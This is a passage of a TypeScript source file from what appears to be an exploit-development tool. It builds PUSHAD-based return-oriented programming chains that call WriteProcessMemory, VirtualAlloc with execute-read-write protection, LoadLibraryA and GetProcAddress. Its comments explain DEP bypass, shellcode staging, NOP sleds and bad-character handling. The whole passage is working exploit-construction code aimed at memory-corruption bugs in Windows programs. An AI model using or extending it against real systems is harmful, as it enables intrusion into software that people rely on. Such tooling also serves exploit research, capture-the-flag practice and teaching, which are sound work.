      "RET-slide PUSHAD mode uses saved ESP as lpAddress; verify ESP points into the shellcode/NOP sled when pushad executes.",
    ], badchars, setupSolver, preferStable);
  } finally {
    setStableAddressHint(prevHint);
  }
}

// -- WriteProcessMemory(hProcess, lpBaseAddress, lpBuffer, nSize, lpNBW) ------
// 5 params: ESI=ret, EBP=hProcess, ESP=lpBaseAddress(saved), EBX=lpBuffer,
// EDX=nSize, ECX=lpNumberOfBytesWritten. EAX is unused.

export interface WriteProcessMemoryParams {
  writeProcessMemory?: number;
  returnAddress?: number;
  lpBuffer?: number;
  nSize?: number;
  writable?: number;
  badchars?: number[];
}

export type WriteProcessMemoryPlan = PushadPlan;

function writeProcessMemorySpecs(params: WriteProcessMemoryParams): RegisterSpec[] {
  return [
    { register: "edi", ...named(params.writeProcessMemory, "WRITEPROCESSMEMORY"), meaning: "WriteProcessMemory (RET dispatches here)" },
    { register: "esi", ...named(params.returnAddress, "RETURN_ADDR"), meaning: "return address after WPM (e.g. shellcode or jmp esp)" },
    { register: "ebp", value: 0xFFFFFFFF, meaning: "hProcess = GetCurrentProcess() pseudo-handle" },
    { register: "ebx", ...named(params.lpBuffer, "LP_BUFFER"), meaning: "lpBuffer (source — shellcode on stack)" },
    { register: "edx", ...named(params.nSize, "NSIZE"), meaning: "nSize (shellcode byte count)" },
    { register: "ecx", ...named(params.writable, "WRITABLE"), meaning: "lpNumberOfBytesWritten (writable dummy)" },
    { register: "eax", value: 0x90909090, meaning: "unused by WPM (nop sled)" },
  ];
}

export function planWriteProcessMemory(index: CapabilityIndex, params: WriteProcessMemoryParams = {}, setupSolver?: RegisterSetupFn, preferStable?: (address: bigint) => boolean): WriteProcessMemoryPlan {
  const prevHint = getStableAddressHint();
  setStableAddressHint(preferStable ?? prevHint);
  try {
    return planPushadChain(index, writeProcessMemorySpecs(params), "WriteProcessMemory", "direct", [
      "direct PUSHAD WriteProcessMemory uses saved ESP as lpBaseAddress; this is only a DEP bypass if that saved ESP is already an executable destination.",
    ], params.badchars ?? [], setupSolver, preferStable);
  } finally {
    setStableAddressHint(prevHint);
  }
}

// -- VirtualAlloc(lpAddress, dwSize, flAllocationType, flProtect) -------------
// 4 params: ESI=ret, EBP=lpAddress, ESP=dwSize(saved), EBX=flAllocationType,
// EDX=flProtect. ECX/EAX are unused.

export interface VirtualAllocParams {
  virtualAlloc?: number;
  returnAddress?: number;
  lpAddress?: number;
  flAllocationType?: number;
  flProtect?: number;
  badchars?: number[];
}

export type VirtualAllocPlan = PushadPlan;

function virtualAllocSpecs(params: VirtualAllocParams): RegisterSpec[] {
  const flAllocationType = (params.flAllocationType ?? 0x1000) >>> 0;
  const flProtect = (params.flProtect ?? 0x40) >>> 0;
  return [
    { register: "edi", ...named(params.virtualAlloc, "VIRTUALALLOC"), meaning: "VirtualAlloc (RET dispatches here)" },
    { register: "esi", ...named(params.returnAddress, "RETURN_ADDR"), meaning: "return address after VirtualAlloc (e.g. push eax ; ret)" },
    { register: "ebp", ...named(params.lpAddress, "LP_ADDRESS"), meaning: "lpAddress (NULL = OS chooses, or specific address)" },
    { register: "ebx", value: flAllocationType, meaning: `flAllocationType = ${hex32(flAllocationType)} (MEM_COMMIT)` },
    { register: "edx", value: flProtect, meaning: `flProtect = ${hex32(flProtect)} (PAGE_EXECUTE_READWRITE)` },
    { register: "ecx", value: 0x90909090, meaning: "unused by VirtualAlloc (junk)" },
    { register: "eax", value: 0x90909090, meaning: "unused by VirtualAlloc (junk)" },
  ];
}

export function planVirtualAlloc(index: CapabilityIndex, params: VirtualAllocParams = {}, setupSolver?: RegisterSetupFn, preferStable?: (address: bigint) => boolean): VirtualAllocPlan {
  const prevHint = getStableAddressHint();
  setStableAddressHint(preferStable ?? prevHint);
  try {
    return planPushadChain(index, virtualAllocSpecs(params), "VirtualAlloc", "direct", [
      "direct PUSHAD VirtualAlloc uses saved ESP as dwSize; verify this size is acceptable or use a different chain shape.",
    ], params.badchars ?? [], setupSolver, preferStable);
  } finally {
    setStableAddressHint(prevHint);
  }
}

// -- LoadLibraryA(lpLibFileName) ----------------------------------------------
// 1 param: EDI=LoadLibraryA, ESI=return addr, EBP=lpLibFileName.
// Remaining registers are unused. LoadLibraryA returns HMODULE in EAX.

export interface LoadLibraryAParams {
  loadLibraryA?: number;
  returnAddress?: number;
  lpLibFileName?: number;
  badchars?: number[];
}

export type LoadLibraryAPlan = PushadPlan;

function loadLibraryASpecs(params: LoadLibraryAParams): RegisterSpec[] {
  return [
    { register: "edi", ...named(params.loadLibraryA, "LOADLIBRARYA"), meaning: "LoadLibraryA (RET dispatches here)" },
    { register: "esi", ...named(params.returnAddress, "RETURN_ADDR"), meaning: "return address after LoadLibraryA (e.g. GetProcAddress chain)" },
    { register: "ebp", ...named(params.lpLibFileName, "LP_LIBFILENAME"), meaning: "lpLibFileName (pointer to DLL name string)" },
    { register: "ebx", value: 0x90909090, meaning: "unused by LoadLibraryA (junk)" },
    { register: "edx", value: 0x90909090, meaning: "unused by LoadLibraryA (junk)" },
    { register: "ecx", value: 0x90909090, meaning: "unused by LoadLibraryA (junk)" },
    { register: "eax", value: 0x90909090, meaning: "unused by LoadLibraryA (junk)" },
  ];
}

export function planLoadLibraryA(index: CapabilityIndex, params: LoadLibraryAParams = {}, setupSolver?: RegisterSetupFn, preferStable?: (address: bigint) => boolean): LoadLibraryAPlan {
  const prevHint = getStableAddressHint();
  setStableAddressHint(preferStable ?? prevHint);
  try {
    return planPushadChain(index, loadLibraryASpecs(params), "LoadLibraryA", "direct", [
      "LoadLibraryA returns HMODULE in EAX; chain the return address to a GetProcAddress stage to consume it.",
      "lpLibFileName must point to a null-terminated ASCII DLL name (e.g. \"ws2_32.dll\") already in memory or staged on the stack.",
    ], params.badchars ?? [], setupSolver, preferStable);
  } finally {
    setStableAddressHint(prevHint);
  }
}

// -- GetProcAddress(hModule, lpProcName) ---------------------------------------
// 2 params: EDI=GetProcAddress, ESI=return addr, EBP=hModule,
// saved ESP=lpProcName (not directly settable). GetProcAddress returns FARPROC
// in EAX.

export interface GetProcAddressParams {
  getProcAddress?: number;
  returnAddress?: number;
  hModule?: number;
  lpProcName?: number;
  badchars?: number[];
}

export type GetProcAddressPlan = PushadPlan;

function getProcAddressSpecs(params: GetProcAddressParams): RegisterSpec[] {
  return [
    { register: "edi", ...named(params.getProcAddress, "GETPROCADDRESS"), meaning: "GetProcAddress (RET dispatches here)" },
    { register: "esi", ...named(params.returnAddress, "RETURN_ADDR"), meaning: "return address after GetProcAddress (e.g. call eax or jmp eax)" },
    { register: "ebp", ...named(params.hModule, "HMODULE"), meaning: "hModule (from LoadLibraryA return value)" },
    { register: "ebx", ...named(params.lpProcName, "LP_PROCNAME"), meaning: "lpProcName (pointer to function name string)" },
    { register: "edx", value: 0x90909090, meaning: "unused by GetProcAddress (junk)" },
    { register: "ecx", value: 0x90909090, meaning: "unused by GetProcAddress (junk)" },
    { register: "eax", value: 0x90909090, meaning: "unused by GetProcAddress (junk)" },
  ];
}

export function planGetProcAddress(index: CapabilityIndex, params: GetProcAddressParams = {}, setupSolver?: RegisterSetupFn, preferStable?: (address: bigint) => boolean): GetProcAddressPlan {
  const prevHint = getStableAddressHint();
  setStableAddressHint(preferStable ?? prevHint);
  try {
    return planPushadChain(index, getProcAddressSpecs(params), "GetProcAddress", "direct", [
      "GetProcAddress returns FARPROC in EAX; chain to a jmp eax / call eax or another stage to dispatch the resolved function.",
      "hModule is typically the EAX return value from a preceding LoadLibraryA call — not directly available in a static PUSHAD frame; consider a flat stdcall frame or IAT slot_call for chained resolution.",
      "lpProcName must point to a null-terminated ASCII function name already in memory or staged on the stack.",
    ], params.badchars ?? [], setupSolver, preferStable);
  } finally {
    setStableAddressHint(prevHint);
  }
}
